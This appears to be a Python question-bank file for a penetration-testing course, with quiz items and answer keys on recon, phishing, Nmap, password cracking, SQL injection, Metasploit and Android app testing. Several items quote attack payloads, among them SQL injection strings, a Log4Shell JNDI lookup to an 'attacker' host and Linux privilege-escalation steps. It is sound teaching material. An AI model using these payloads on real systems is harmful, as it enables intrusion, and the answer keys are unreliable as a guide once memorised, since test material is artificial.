"""Scenario / harder questions distributed across modules."""
from qb import *

# ---------- Unit 1 ----------
mod("m03"); topic("Scenarios")
M(2, "You must map a target's subdomains without sending a single packet to its servers. Best option?", ["Certificate transparency (crt.sh) and passive DNS sources", "gobuster dns", "Nmap -sL", "Zone transfer"], 0,
  "Brute-forcing and zone transfers query the target's DNS servers, so they are active.")
M(3, "Your passive recon shows the client's main site behind Cloudflare. Why might you still find the origin server's real IP?", ["Historical DNS records, other subdomains (e.g. mail, ftp) or certificates may point directly at it", "Cloudflare publishes it", "Ping always reveals it", "You can't, ever"], 0,
  "Origin exposure lets attackers bypass the WAF. Report it and restrict origin access to Cloudflare IPs.")
M(2, "Which recon finding is MOST likely to give immediate access?", ["Valid credentials in a public GitHub repo", "The company's founding year", "The CEO's favourite colour", "The office address"], 0,
  "Leaked secrets are high-impact; report and rotate immediately.")
M(2, "Which DNS record type would reveal the hostname of a company's SIP/VoIP or LDAP services?", ["SRV", "MX", "A", "PTR"], 0,
  "SRV records like _ldap._tcp.dc._msdcs.domain reveal Active Directory domain controllers.")
O(2, "Order the DNS lookups a tester typically runs.", ["Find NS servers", "Attempt zone transfer on each NS", "Query common records (A, MX, TXT)", "Brute-force subdomains", "Reverse lookups on found IP ranges"],
  "Zone transfer first: if it works it saves all the brute forcing.")

mod("m04"); topic("Scenarios")
M(2, "An email from 'IT Support' asks staff to 'validate your Office 365 login' via a link to login-microsoftonline.support-portal.co. Which attack type?", ["Credential-harvesting phishing", "Vishing", "Tailgating", "Baiting"], 0,
  "Real Microsoft logins use login.microsoftonline.com.")
M(2, "An attacker leaves USB drives labelled 'Salary revisions 2026' in the office car park. This exploits which principle?", ["Curiosity (baiting)", "Authority", "Scarcity", "Reciprocity"], 0,
  "Even security-aware staff often plug in such drives.")
M(2, "During an authorised vishing test, the helpdesk resets a 'manager's' password after the caller gave only the manager's name and employee ID found on LinkedIn. The key finding is:", ["Weak caller identity verification at the helpdesk", "Weak password policy", "Open ports", "Missing antivirus"], 0,
  "Recommend call-back verification or MFA-based identity checks before resets.")
M(2, "Which social engineering countermeasure addresses tailgating specifically?", ["Mantraps/turnstiles and staff challenging unknown people", "Spam filters", "DMARC", "Password managers"], 0,
  "Physical controls plus a 'challenge politely' culture.")
M(2, "An attacker posing as a new joiner's 'buddy' on WhatsApp asks for VPN setup screenshots. Which defence works best?", ["Policy that IT never asks for credentials or config via chat, plus awareness training", "Firewall rules", "Patching", "Longer passwords"], 0,
  "Clear policies let employees recognise abnormal requests.")
X(2, "Match the attack to the channel.", [("Smishing", "SMS"), ("Vishing", "Phone call"), ("Phishing", "Email"), ("Angler phishing", "Fake customer-support social media accounts")],
  "Angler phishing targets people complaining publicly to brands.")
M(3, "Adversary-in-the-middle (AiTM) phishing kits like Evilginx can bypass SMS/app MFA because they:", ["Proxy the real login page and steal the session cookie after MFA completes", "Crack OTPs", "Disable MFA on the server", "Use SIM swapping"], 0,
  "Phishing-resistant MFA (FIDO2/passkeys) defeats AiTM because the origin won't match.")
M(2, "Which metric from a phishing simulation is MOST useful for the SOC?", ["How quickly the first user reported the email", "Total emails sent", "Email size", "Number of images"], 0,
  "Fast reporting means faster containment in a real attack.")

mod("m05"); topic("Scenarios")
M(2, "You need to scan a /16 network (65,536 IPs) quickly for web servers only. Best approach?", ["Ping/ARP sweep or masscan for 80/443 first, then targeted Nmap -sV on hits", "nmap -p- -A on the whole /16", "Manual telnet", "Nikto on every IP"], 0,
  "Discover broadly, then dig deep on a small set.")
M(3, "A firewall blocks your SYN scan but you suspect it is stateless. Which scan helps map its rules?", ["ACK scan (-sA)", "Connect scan (-sT)", "Version scan (-sV)", "Ping scan (-sn)"], 0,
  "Stateless filters let unsolicited ACKs through to unfiltered ports, which reply RST.")
M(2, "Nmap shows 'Host seems down' but you know the server is up. What should you try?", ["-Pn to skip host discovery", "-sn", "-O only", "Give up"], 0,
  "The host is probably dropping ping probes.")
M(2, "Which scan would most likely be noticed in the web server's access logs?", ["-sT connect scan with -sV on port 80", "-sS SYN scan only", "ARP ping", "Passive DNS"], 0,
  "Version detection sends real HTTP requests, which get logged.")
OUT(3, "What does this Nmap output suggest about the network?",
"""PORT    STATE      SERVICE
22/tcp  open       ssh
80/tcp  open       http
443/tcp unfiltered https""",
  ["This came from mixed probes: an ACK scan showed 443 unfiltered (reachable through the firewall), not necessarily open", "443 is closed for sure", "The host is Windows", "Everything is filtered"], 0,
  "'unfiltered' only appears with ACK scans: reachable, but open/closed unknown.")
M(2, "SNMP UDP/161 responds to the community string 'public'. What's the next enumeration step?", ["snmpwalk to pull system info, processes, users and interfaces", "Run Hydra on SSH", "Crack WPA", "Run sqlmap"], 0,
  "Also try 'private' to check for write access. Report default community strings.")
M(2, "enum4linux returns a list of domain users from a null session. How can this help later phases?", ["The usernames can be used for password spraying (if allowed)", "It patches the server", "It shows Wi-Fi keys", "Nothing"], 0,
  "Valid usernames cut brute-force effort dramatically.")
M(2, "Which flag gives a progress update while an Nmap scan runs (or press a key during the scan)?", ["--stats-every 30s (or press Space)", "-v0", "-oN", "-n"], 0,
  "Pressing any key during a scan also prints status.")
M(2, "-n in Nmap means:", ["Never do reverse DNS resolution (faster, quieter)", "Null scan", "No ports", "Network mode"], 0,
  "Avoiding DNS lookups also stops your scan from querying the client's DNS.")

mod("m06"); topic("Scenarios")
M(2, "OpenVAS reports 120 issues on a web server. What is the professional next step?", ["Validate and de-duplicate findings, then prioritise by exploitability and business impact", "Paste all 120 into the report", "Delete low ones", "Run Hail Mary"], 0,
  "Clients value accurate, prioritised findings over raw scanner dumps.")
M(2, "Two vulnerabilities: A) CVSS 9.8 on an isolated lab server, B) CVSS 7.5 on the internet-facing payment portal with a public exploit. Which do you prioritise?", ["B: exposure and active exploitability outweigh raw score", "A: higher score always wins", "Neither", "Both equally"], 0,
  "Risk = severity x likelihood x business impact.")
M(2, "A scanner flags 'SSL certificate is self-signed' on an internal admin panel. Typical severity?", ["Low to Medium, depending on context", "Critical", "None", "Always High"], 0,
  "Self-signed certs enable MITM if users click through warnings.")
M(2, "Your unauthenticated scan found 5 issues; the authenticated scan found 60. Why?", ["The authenticated scan can check local patch levels and configurations", "Authenticated scans invent issues", "The network changed", "It's a bug"], 0,
  "Missing patches are invisible from outside but exploitable after initial access.")
M(2, "What does a 'vulnerability' marked 'Informational' typically mean?", ["Useful information with no direct security impact (e.g. version banner)", "Critical risk", "False positive", "A zero-day"], 0,
  "Info findings support other findings.")
T(2, "Type the Nmap command to run the vulners NSE script with version detection against 10.10.10.5.", ["nmap -sV --script vulners 10.10.10.5", "nmap -sV --script=vulners 10.10.10.5", "nmap --script vulners -sV 10.10.10.5", "nmap --script=vulners -sV 10.10.10.5"],
  "vulners maps detected versions to CVEs, a lightweight vulnerability scan.")
M(2, "Which is a COMPLETE vulnerability finding title?", ["Outdated OpenSSH 7.2p2 on 10.10.10.5 allows username enumeration (CVE-2016-6210)", "SSH bad", "Port 22", "Vulnerability"], 0,
  "Good titles state the what, where and impact.")
M(3, "CVSS vector AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H most likely describes:", ["A local privilege escalation", "Remote unauthenticated RCE", "Reflected XSS", "Physical attack"], 0,
  "Local vector + low privileges required + full impact = classic local privesc (score 7.8).")

mod("m07"); topic("Scenarios")
M(2, "You captured an NTLMv2 hash with Responder. What's the right Hashcat mode?", ["-m 5600 (NetNTLMv2)", "-m 1000 (NTLM)", "-m 0", "-m 3200"], 0,
  "NetNTLMv2 is a challenge-response, not a plain NTLM hash. It can't be passed, only cracked or relayed.")
M(2, "A login form locks accounts after 5 failures. The authorised test needs to check for weak passwords. Best approach?", ["Spray 1-2 common passwords across many accounts, below the lockout threshold", "Brute force one account with rockyou", "Skip testing", "Disable lockout"], 0,
  "Always confirm the lockout policy and agree on spraying limits with the client.")
M(3, "You have the NTLM hash of a local admin, and the same local admin password is used on all workstations. What attack does this enable?", ["Pass-the-hash lateral movement across all workstations", "SQL injection", "DNS spoofing", "Kerberoasting"], 0,
  "Recommend LAPS so each machine has a unique local admin password.")
M(3, "Kerberoasting works by:", ["Requesting service tickets for accounts with SPNs and cracking them offline", "Brute-forcing Kerberos online", "Spoofing ARP", "Exploiting SMBv1"], 0,
  "Any domain user can request them. Mitigate with long random service account passwords (or gMSA).")
M(2, "Which hashes can be cracked fastest on a GPU?", ["MD5/NTLM", "bcrypt", "scrypt", "Argon2id"], 0,
  "Fast hashes do billions of guesses per second; slow ones do thousands.")
M(2, "A Linux box has /etc/shadow readable by all users. Why is this critical?", ["Any user can copy hashes and crack them offline, including root's", "It deletes users", "It's normal", "It enables SSH"], 0,
  "Correct permissions are 640 root:shadow (or 600).")
OUT(2, "What do you learn from this Linux privesc check?",
"""$ ls -l /etc/passwd
-rw-rw-rw- 1 root root 2741 Jan 10 10:12 /etc/passwd""",
  ["/etc/passwd is world-writable: you can add a root-UID user and escalate", "Nothing", "Only read access", "The file is encrypted"], 0,
  "Adding a line with UID 0 and a known password hash gives instant root.")
M(2, "A Windows service runs as LocalSystem from C:\\Apps\\svc.exe and 'Everyone' has write access to C:\\Apps. What's the attack?", ["Replace svc.exe with a malicious binary and restart the service to run as SYSTEM", "Phishing", "XSS", "ARP spoofing"], 0,
  "Weak file permissions on service binaries are a classic Windows privesc.")
M(2, "Which keylogger is hardest for antivirus to detect?", ["A hardware keylogger inline with the keyboard cable", "A simple user-mode program", "A browser extension", "A Python script"], 0,
  "It has no software footprint on the host.")
M(2, "Credential Guard on Windows protects against:", ["Theft of NTLM hashes and Kerberos tickets from LSASS memory (e.g. Mimikatz)", "Phishing emails", "SQL injection", "Wi-Fi attacks"], 0,
  "It isolates secrets using virtualisation-based security.")
M(2, "Which file on Linux records sudo usage and authentication attempts on Debian/Ubuntu?", ["/var/log/auth.log", "/var/log/kern.log", "/etc/sudoers", "/var/www/log"], 0,
  "Defenders review it to detect privilege escalation attempts.")
T(2, "Type the Hashcat command to crack NTLM hashes in ntlm.txt with rockyou.txt.", ["hashcat -m 1000 ntlm.txt rockyou.txt", "hashcat -m 1000 -a 0 ntlm.txt rockyou.txt", "hashcat -a 0 -m 1000 ntlm.txt rockyou.txt"],
  "NTLM = mode 1000.")
T(2, "Type the John command to crack a password-protected ZIP: first convert secret.zip to a hash file zip.hash.", ["zip2john secret.zip > zip.hash"],
  "Similar helpers: ssh2john, pdf2john, office2john, rar2john.")

# ---------- Unit 2 ----------
mod("m08"); topic("Scenarios")
M(2, "You're on a client's guest Wi-Fi and want to show that users' traffic could be intercepted. Which first check is safest and in scope?", ["Confirm client isolation and scope with the client before any active MITM", "Immediately ARP-poison everyone", "Crack the WPA key", "Run DNS spoofing on all users"], 0,
  "Active MITM affects real users. Get explicit approval and limit to test devices.")
M(2, "Which Wireshark filter finds HTTP POST requests (often logins)?", ["http.request.method == \"POST\"", "tcp.port == 22", "dns", "arp"], 0,
  "Combine with 'Follow HTTP Stream' to view submitted form data.")
T(2, "Type the Wireshark display filter to show only ARP traffic.", ["arp"], "Floods of gratuitous ARP replies suggest ARP poisoning.")
T(3, "Type the Wireshark filter that shows ARP replies (opcode 2) only.", ["arp.opcode == 2", "arp.opcode==2"],
  "Opcode 1 = request, 2 = reply. Unsolicited replies are suspicious.")
M(3, "Why does DNS spoofing via Ettercap often fail against modern browsers visiting HTTPS banking sites?", ["The fake server can't present a valid certificate for the real domain, and HSTS blocks click-through", "Ettercap is broken", "DNS uses TCP", "Browsers ignore DNS"], 0,
  "The attacker controls name resolution but not the CA-signed certificate.")
M(2, "Session cookies sent with every request over plain HTTP on a coffee shop Wi-Fi can be:", ["Sniffed and replayed to hijack the session", "Only read by the server", "Automatically encrypted", "Ignored by attackers"], 0,
  "HTTPS and the Secure cookie flag prevent this.")
M(2, "Which attack lets a victim keep internet access while the attacker silently reads traffic?", ["ARP poisoning with IP forwarding enabled", "MAC flooding without forwarding", "DHCP starvation alone", "Deauth flood"], 0,
  "Forwarding keeps the victim connected, so the attack goes unnoticed.")
M(2, "Which header-level clue in Burp suggests a session token is predictable?", ["Sequential IDs like SESSION=1001, 1002, 1003 across logins", "Long random 32-byte hex values", "Set-Cookie with HttpOnly", "Expires in 15 min"], 0,
  "Burp Sequencer statistically analyses token randomness.")
M(2, "Burp Sequencer is used to:", ["Analyse the randomness of session tokens", "Send many payloads", "Decode Base64", "Spider websites"], 0,
  "Low entropy means tokens can be predicted.")
X(2, "Match the attack to its main countermeasure.",
  [("ARP poisoning", "Dynamic ARP Inspection"), ("Session hijacking via XSS", "HttpOnly cookies + output encoding"),
   ("DNS spoofing", "DNSSEC / DoH"), ("SSL stripping", "HSTS preload"), ("Rogue DHCP", "DHCP snooping")],
  "Pair each attack with a specific control when writing mitigation strategies.")
M(2, "A 'sidejacking' attack refers to:", ["Stealing session cookies by sniffing, then using them in the attacker's browser", "Attacking the side of a server", "A physical attack", "Cracking hashes"], 0,
  "Same idea as Firesheep.")
M(2, "Which Ettercap mode is used for an ARP MITM between two specific hosts?", ["-M arp:remote", "-M dhcp", "-T only", "-P dns_spoof only"], 0,
  "Target syntax in Ettercap 0.8+: /IP// /IP//")

mod("m09"); topic("Scenarios")
M(2, "The URL product.php?id=5 shows product 5; id=6-1 also shows product 5. What does this suggest?", ["The input is evaluated arithmetically by the SQL engine: likely injectable numeric parameter", "Nothing", "XSS", "CSRF"], 0,
  "The database computed 6-1 = 5, proving input is inside the SQL statement.")
M(2, "id=5' returns an error but id=5'' (two quotes) works normally. This indicates:", ["A string context injection: the doubled quote is an escaped literal quote", "No vulnerability", "A WAF block", "A server crash"], 0,
  "Balanced vs unbalanced quotes are a classic manual SQLi test.")
OUT(2, "After  ' UNION SELECT NULL,NULL,NULL-- -  the page loads normally, but with two NULLs it errors. Conclusion?",
"""' UNION SELECT NULL,NULL-- -       -> error: different number of columns
' UNION SELECT NULL,NULL,NULL-- -  -> 200 OK""",
  ["The original query returns 3 columns", "2 columns", "SQLi is impossible", "The DB is Oracle"], 0,
  "Next, find which columns are displayed by replacing NULLs with strings like 'a'.")
OUT(3, "What does this UNION injection output reveal?",
"""Product: admin
Price:   5f4dcc3b5aa765d61d8327deb882cf99""",
  ["Usernames and unsalted MD5 password hashes were extracted (this hash is 'password')", "A product listing", "An encrypted price", "Nothing useful"], 0,
  "Combined findings: SQL injection + weak password storage. Report both.")
M(3, "In Oracle, a UNION SELECT needs a FROM clause even for constants. Which table is used?", ["dual", "information_schema", "sysobjects", "master"], 0,
  "e.g. ' UNION SELECT NULL,NULL FROM dual--")
M(2, "Which HTTP request would you save from Burp to feed sqlmap with cookies and POST data?", ["The full raw request via 'Copy to file' (used with sqlmap -r)", "Only the URL", "Only the cookie", "A screenshot"], 0,
  "sqlmap then tests the exact same request context.")
S(2, "PHP: click the vulnerable line.",
  ["$id = (int)$_GET['id'];",
   "$stmt = $pdo->prepare('SELECT title FROM posts WHERE id = ?');",
   "$stmt->execute([$id]);",
   "$search = $_GET['q'];",
   "$rows = $pdo->query(\"SELECT title FROM posts WHERE title LIKE '%$search%'\");"], [4],
  "The search query concatenates input. Use a prepared statement with the LIKE value bound: execute(['%'.$search.'%']).")
S(3, "C#: click the vulnerable line.",
  ["var user = Request.Form[\"user\"];",
   "var cmd = new SqlCommand(\"SELECT * FROM Users WHERE Name = @n\", conn);",
   "cmd.Parameters.AddWithValue(\"@n\", user);",
   "var audit = new SqlCommand(\"INSERT INTO Audit VALUES ('\" + user + \"')\", conn);"], [3],
  "Even 'harmless' audit/log queries can be injected. Every query must be parameterised.", lang="csharp")
M(2, "Which response best proves SQLi impact in a report without harming the client?", ["Database version and current user, plus a count of rows in the users table", "Dropping a table", "Dumping all customer records", "Changing the admin password"], 0,
  "Minimal, non-destructive evidence.")
M(2, "Why do blind SQLi attacks take many requests?", ["Data is extracted one bit/character at a time via true/false or time delays", "The DB is slow", "UNION is required", "Networks drop packets"], 0,
  "sqlmap automates this, often with binary search on character values.")
M(2, "A login uses a prepared statement but the 'remember me' cookie value is concatenated into a query. Is the app safe?", ["No: every query using untrusted input must be parameterised, including cookie-based ones", "Yes, login is safe", "Cookies can't be modified", "Only if HTTPS"], 0,
  "Attackers control cookies fully via Burp.")
M(3, "The payload  admin'/**/OR/**/1=1-- -  uses /**/ instead of spaces to:", ["Bypass filters/WAFs that block spaces", "Comment out the whole query", "Encrypt it", "Make it slower"], 0,
  "Inline comments act as whitespace in MySQL. Blacklist filtering is fragile.")
M(2, "Which MySQL function is commonly used in error-based SQLi to leak data in an error message?", ["extractvalue() / updatexml()", "sleep()", "now()", "count()"], 0,
  "Invalid XPath errors echo the injected subquery's result.")
M(2, "Least privilege for the web app's DB account would have prevented:", ["An attacker using SQLi to drop tables or read unrelated databases", "All SQL injection", "XSS", "Phishing"], 0,
  "It limits impact, but doesn't fix the injection itself.")

mod("m10"); topic("Scenarios")
M(2, "Your reverse shell from a target in a HackTheBox/TryHackMe lab never connects. LHOST is set to your Wi-Fi IP. Likely fix?", ["Set LHOST to your VPN interface (tun0) IP", "Change RPORT", "Use a bind shell only", "Restart Kali"], 0,
  "The target can only route back to you over the VPN.")
M(2, "A target's outbound firewall only allows ports 80 and 443. Which LPORT choice is smartest?", ["443", "4444", "31337", "1337"], 0,
  "Use allowed egress ports for reverse connections.")
M(2, "You got a basic command shell session in Metasploit. How do you upgrade it to Meterpreter?", ["sessions -u <id> (post/multi/manage/shell_to_meterpreter)", "getsystem", "migrate", "background"], 0,
  "Meterpreter gives far more post-exploitation features.")
M(2, "Which module would you use to scan a subnet for hosts vulnerable to MS17-010 without exploiting them?", ["auxiliary/scanner/smb/smb_ms17_010", "exploit/windows/smb/ms17_010_eternalblue", "post/windows/gather/hashdump", "exploit/multi/handler"], 0,
  "Auxiliary scanners check safely; exploits run payloads.")
T(2, "Inside msfconsole, type the command to set RHOSTS for ALL modules to 10.10.10.5.", ["setg rhosts 10.10.10.5"],
  "setg saves typing when using several modules against the same host.")
M(2, "In Meterpreter, 'run post/windows/gather/enum_applications' would:", ["List installed applications on the compromised Windows host", "Exploit an app", "Delete apps", "Install Meterpreter"], 0,
  "Post modules gather intelligence for further steps.")
M(2, "Your exploit crashed the client's production service. What should you do?", ["Stop, notify the client contact immediately per RoE and document what happened", "Hide it", "Try again quickly", "Blame the client"], 0,
  "Transparency builds trust and allows quick recovery.")
X(2, "Match the Metasploit command to the scenario.",
  [("check", "Verify vulnerability safely before exploiting"), ("sessions -i 1", "Return to your shell"), ("db_nmap -sV 10.10.10.0/24", "Scan and store results"),
   ("search cve:2017-0144", "Find modules by CVE"), ("info", "Read references and targets of a module")],
  "Efficient msfconsole use is a lab exam skill.")
M(2, "Which Meterpreter command lists network interfaces to plan pivoting?", ["ipconfig (or ifconfig)", "hashdump", "keyscan_start", "clearev"], 0,
  "A second interface on another subnet means pivoting is possible.")
M(3, "Payload 'linux/x64/shell_reverse_tcp' (single) vs 'linux/x64/shell/reverse_tcp' (staged): which can be caught with a plain netcat listener?", ["The single/stageless shell_reverse_tcp", "The staged one", "Both", "Neither"], 0,
  "Staged payloads need Metasploit's handler to send the second stage.")

mod("m11"); topic("Scenarios")
M(2, "You want to brute-force a web login form (POST) with a username list and password list. Which tool fits best?", ["Hydra (http-post-form) or Burp Intruder", "Nmap -sV", "Wireshark", "apktool"], 0,
  "Only within agreed limits to avoid lockouts.")
M(2, "You need to find which Windows hosts in an AD network accept a set of credentials. Best tool?", ["NetExec / CrackMapExec", "Nikto", "WPScan", "Maltego"], 0,
  "e.g. nxc smb 10.10.10.0/24 -u user -p pass")
M(2, "You need to reverse engineer an Android APK quickly to read its Java logic. Best tool?", ["jadx-gui", "Hydra", "Ettercap", "Nessus"], 0,
  "jadx decompiles DEX directly.")
M(2, "Which Kali tool maps Active Directory relationships to find attack paths to Domain Admin?", ["BloodHound", "sqlmap", "Gobuster", "Aircrack-ng"], 0,
  "SharpHound collectors gather the data; BloodHound graphs it.")
M(2, "You found a login page and want to test it for SQLi automatically. Which tool?", ["sqlmap", "John", "Responder", "netdiscover"], 0,
  "Provide the POST request with -r or --data.")
M(2, "A case-study lesson from Equifax and WannaCry together is:", ["Known vulnerabilities with available patches cause most large breaches", "Zero-days cause all breaches", "Phishing is the only threat", "Firewalls stop everything"], 0,
  "Patch management is unglamorous but critical.")
M(2, "Log4Shell exploitation typically used which protocol to fetch the attacker's malicious Java class?", ["LDAP (via JNDI lookup)", "SMTP", "ARP", "ICMP"], 0,
  "${jndi:ldap://attacker/x} made the server contact the attacker's LDAP server.")
M(2, "Which recent trend do many 2023-2025 case studies show about initial access?", ["Attackers increasingly exploit edge devices (VPNs, firewalls, file-transfer apps)", "Physical break-ins dominate", "Only Wi-Fi cracking", "Only USB drops"], 0,
  "Examples: Ivanti, Fortinet, Citrix, MOVEit.")
T(1, "Type the command to unzip the rockyou wordlist in Kali.", ["sudo gunzip /usr/share/wordlists/rockyou.txt.gz", "gunzip /usr/share/wordlists/rockyou.txt.gz"],
  "In newer Kali, the 'wordlists' command can also do it for you.")
M(2, "Which file in Kali lists the DNS resolver your system uses?", ["/etc/resolv.conf", "/etc/hosts.allow", "/etc/shadow", "/etc/fstab"], 0,
  "Useful when testing DNS spoofing in labs.")

# ---------- Unit 3 ----------
mod("m12"); topic("Scenarios")
M(2, "A login activity is declared exported=\"true\" with no permission, and a SecretActivity after login is also exported. What can an attacker app do?", ["Launch SecretActivity directly, bypassing login", "Nothing", "Only read logs", "Root the phone"], 0,
  "Check exported activities with Drozer or adb shell am start.")
T(2, "Type the adb shell command to start activity com.bank/.SecretActivity directly.", ["adb shell am start -n com.bank/.SecretActivity", "am start -n com.bank/.SecretActivity"],
  "The activity manager (am) can launch exported activities.")
M(2, "An app saves the user's PIN in onSaveInstanceState and logs the Bundle. Which risk is this?", ["Sensitive data leakage via logs", "SQL injection", "ARP poisoning", "Weak TLS"], 0,
  "Never log Bundles that may contain sensitive state.")
M(2, "Which lifecycle callback is the best place to hide sensitive data before the app goes to the background?", ["onPause()", "onCreate()", "onStart()", "onRestart()"], 0,
  "Combined with FLAG_SECURE to protect the recents thumbnail.")
O(2, "Order the callbacks when the user presses Home and then returns to the app.",
  ["onPause()", "onStop()", "onRestart()", "onStart()", "onResume()"],
  "The activity isn't destroyed when going Home, just stopped.")
M(2, "A ContentProvider without android:readPermission and exported=true allows:", ["Any app on the device to read its data", "Only the system to read it", "Nobody to read it", "Only root"], 0,
  "Protect providers with permissions or set exported=false.")
M(2, "Which UI control would you use for a 'Remember me' option?", ["CheckBox", "Spinner", "ImageView", "ProgressBar"], 0,
  "Then think about how the 'remembered' token is stored securely.")
M(2, "WebView vs Custom Tabs for showing an external login page: which is safer?", ["Custom Tabs / the system browser, because the app can't read or inject into the page", "WebView with JS bridge", "Both equal", "Neither works"], 0,
  "OAuth best practice (RFC 8252) forbids embedded WebViews for login.")
M(2, "android:launchMode and taskAffinity misuse is related to which attack?", ["Task hijacking (StrandHogg)", "SQL injection", "DNS spoofing", "Kerberoasting"], 0,
  "Set taskAffinity=\"\" for sensitive activities.")
X(2, "Match the manifest attribute to its security meaning.",
  [("android:exported", "Whether other apps can invoke the component"), ("android:permission", "Permission required to access the component"),
   ("android:debuggable", "Whether a debugger can attach"), ("android:allowBackup", "Whether app data can be backed up"),
   ("android:usesCleartextTraffic", "Whether plain HTTP is allowed")],
  "Your first five checks in any Android manifest review.")

mod("m13"); topic("Scenarios")
M(2, "jadx shows: if (RootBeer.isRooted()) { finish(); }. During an authorised test you want to continue on a rooted emulator. Quickest option?", ["Hook isRooted() with Frida/objection to return false", "Buy a new phone", "Report the app as secure", "Decompile Android itself"], 0,
  "Shows client-side checks are bypassable. Recommend server-side attestation too.")
M(2, "Burp shows no traffic from an app even though the browser traffic works through the proxy. Most likely cause?", ["Certificate pinning or the app not trusting user CAs", "Burp is broken", "The app has no network", "Wi-Fi is off"], 0,
  "Check the app's network security config and pinning implementation.")
M(2, "You find the string 'AIzaSy...' in an APK. What is it most likely?", ["A Google API key", "A JWT", "An AWS secret", "A password hash"], 0,
  "Test whether it's restricted. Unrestricted keys can be abused for billing or data access.")
M(2, "In jadx you find: String key = \"MySecretKey12345\"; Cipher.getInstance(\"AES/ECB/PKCS5Padding\"). Findings?", ["Hard-coded key and ECB mode: insufficient cryptography", "All good", "Only a performance issue", "Insecure communication"], 0,
  "Use the Android Keystore and AES-GCM.")
T(2, "Type the frida command that lists running processes on a USB-connected device.", ["frida-ps -U", "frida-ps -Ua", "frida-ps -Uai"],
  "-U = USB device. frida-server must be running on the device.")
T(2, "Type the objection command to attach to the app com.example.bank.", ["objection -g com.example.bank explore", "objection --gadget com.example.bank explore"],
  "explore opens an interactive REPL with commands like android sslpinning disable.")
M(2, "After dynamic testing, you find databases/app.db with a 'cards' table storing full card numbers in plaintext. Category?", ["Insecure Data Storage (M9)", "Supply chain (M2)", "Binary protections (M7)", "Privacy only"], 0,
  "Card data must never be stored in plaintext. It also breaks PCI DSS.")
M(2, "Which tool converts a DEX file into a JAR for viewing in JD-GUI?", ["dex2jar (d2j-dex2jar)", "apksigner", "zipalign", "adb"], 0,
  "jadx usually makes this step unnecessary.")
M(2, "Why must you run zipalign / apksigner after rebuilding an APK?", ["Android requires a valid signature, and alignment improves loading", "To encrypt it", "To obfuscate it", "To upload it"], 0,
  "apksigner sign --ks my.keystore app.apk")
M(3, "An app checks a license in a native function Java_com_app_Lic_check returning 0/1. A Frida script replacing its return value to 1 shows:", ["Client-side native checks can be bypassed; licensing must be validated server-side", "Native code is unbreakable", "Frida can't hook native code", "Licensing is secure"], 0,
  "Interceptor.replace / Interceptor.attach work on exported native symbols.")
M(2, "MobSF dynamic analysis requires:", ["An emulator/VM (e.g. Genymotion or AVD) connected to MobSF", "Only the source code", "Internet only", "An iPhone"], 0,
  "It captures traffic, logs and runtime behaviour automatically.")
M(2, "Static analysis finds INTERNET, READ_SMS and SEND_SMS permissions in a 'flashlight' app. What's the concern?", ["Permissions far beyond the app's purpose suggest malicious behaviour (e.g. SMS fraud or OTP theft)", "Normal for flashlights", "Only battery drain", "No concern"], 0,
  "Permission review is a quick, powerful static check.")
M(2, "Which file reveals the app's signing certificate details?", ["META-INF/*.RSA (or the APK v2/v3 signing block)", "res/layout/main.xml", "classes.dex", "assets/www/index.html"], 0,
  "keytool -printcert -jarfile app.apk shows it.")

mod("m14"); topic("Scenarios")
M(2, "Drozer shows an exported service com.app.SyncService. Which Drozer module helps you understand how to interact with it?", ["app.service.info -a com.app", "app.package.list", "scanner.provider.finduris", "app.broadcast.sniff"], 0,
  "Then app.service.send can send messages to it.")
M(2, "Drozer: 'run app.broadcast.info -a com.app' lists:", ["Broadcast receivers exported by the app", "Activities", "Providers", "Permissions only"], 0,
  "Check what actions they perform when triggered.")
M(2, "A hybrid Ionic app stores the JWT in localStorage and has an XSS bug. What can an attacker do?", ["Steal the JWT via injected JS and impersonate the user", "Nothing; localStorage is safe", "Only crash the app", "Read SMS directly always"], 0,
  "Store tokens in secure native storage and fix the XSS with output encoding and CSP.")
M(2, "Which OWASP Mobile 2024 category covers 'app sends analytics with the user's precise location and contacts to a third party without consent'?", ["M6 Inadequate Privacy Controls", "M10 Cryptography", "M7 Binary Protections", "M1 Credentials"], 0,
  "Also relevant to India's DPDP Act 2023.")
M(2, "Which OWASP Mobile 2024 category covers 'the app's login API has no rate limiting on OTP verification'?", ["M3 Insecure Authentication/Authorization", "M9 Data Storage", "M2 Supply Chain", "M8 Misconfiguration"], 0,
  "A 4-digit OTP with no rate limit falls in at most 10,000 attempts.")
OUT(2, "Burp Intruder results on a mobile OTP endpoint. What's the finding?",
"""Payload   Status  Length
0000      200     41   {"ok":false}
0001      200     41   {"ok":false}
...
4821      200     212  {"ok":true,"token":"eyJ..."}""",
  ["No rate limiting on OTP verification: the OTP was brute-forced (4821)", "Server error", "OTP is secure", "Weak TLS"], 0,
  "Fix: limit attempts, expire OTPs quickly and lock after a few failures.")
M(2, "Which recommendation best fixes an exported activity that must stay exported for a partner app?", ["Protect it with a custom permission of protectionLevel 'signature'", "Remove all permissions", "Make it debuggable", "Rename the activity"], 0,
  "Only apps signed with the same key can then call it.")
M(2, "Capacitor/Cordova plugins expose native features to JS. A security review should check:", ["Which plugins are installed and whether untrusted content can call them", "Only the app icon", "Only the CSS", "Nothing"], 0,
  "Remove unused plugins to reduce attack surface.")
M(2, "Which practice app teaches mobile pentesting with flags and uses Frida bypass challenges?", ["OWASP UnCrackable / MAS Crackmes", "DVWA", "Metasploitable", "Juice Shop only"], 0,
  "The OWASP MAS crackmes are designed for reverse engineering practice.")
X(2, "Match the mobile tool to its testing phase.",
  [("jadx / apktool", "Static analysis & reverse engineering"), ("Burp Suite", "Traffic interception / API testing"),
   ("Frida / objection", "Runtime instrumentation"), ("Drozer", "IPC/component testing"), ("MobSF", "Automated static+dynamic scanning")],
  "Each tool appears in your Unit 3 syllabus or its lab references.")
